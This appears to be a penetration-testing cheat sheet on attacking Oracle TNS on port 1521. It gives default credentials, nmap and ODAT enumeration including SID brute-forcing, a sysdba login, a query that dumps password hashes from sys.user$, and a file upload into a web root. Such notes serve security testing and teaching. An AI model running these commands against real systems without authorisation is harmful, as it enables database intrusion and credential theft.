# Port 1521 - Oracle TNS

Oracle Transparent Network Substrate (TNS) facilitates communication between Oracle databases and applications over TCP/1521.

- **Config files** (`$ORACLE_HOME/network/admin`): `tnsnames.ora` (client-side) and `listener.ora` (server-side).
- **Default credentials**: Oracle 9 (`CHANGE_ON_INSTALL`), Oracle DBSNMP (`dbsnmp`), common test (`scott/tiger`).

## ODAT Setup

```bash
sudo apt-get install libaio1 python3-dev alien python3-scapy build-essential libgmp-dev -y
git clone https://github.com/quentinhardy/odat.git
cd odat/ && git submodule init && git submodule update
# Download instantclient-basic & instantclient-sqlplus 21.12, unzip, and set:
export LD_LIBRARY_PATH=instantclient_21_12:$LD_LIBRARY_PATH
export PATH=$LD_LIBRARY_PATH:$PATH
pip3 install cx_Oracle colorlog termcolor passlib python-libnmap pycryptodome
```

## Enumeration

### Nmap

```bash
sudo nmap -p1521 -sV <TARGET_IP> --open
sudo nmap -p1521 -sV <TARGET_IP> --open --script oracle-sid-brute
```

### ODAT

```bash
./odat.py all -s <TARGET_IP>
```

## Interaction & Post-Exploitation (`sqlplus`)

```bash
sqlplus scott/tiger@<TARGET_IP>/XE
sqlplus scott/tiger@<TARGET_IP>/XE as sysdba
```

If `libsqlplus.so` is missing:

```bash
sudo apt install oracle-instantclient-basic oracle-instantclient-devel oracle-instantclient-sqlplus -y
sudo sh -c "echo /usr/lib/oracle/12.2/client64/lib > /etc/ld.so.conf.d/oracle-instantclient.conf"
sudo ldconfig
```

Useful SQL queries:

```sql
select table_name from all_tables;
select * from user_role_privs;
select name, password from sys.user$;
```

## File Upload (`odat.py utlfile`)

```bash
echo "Oracle File Upload Test" > testing.txt
./odat.py utlfile -s <TARGET_IP> -d XE -U scott -P tiger --sysdba --putFile C:\\inetpub\\wwwroot testing.txt ./testing.txt
curl -X GET http://<TARGET_IP>/testing.txt
```
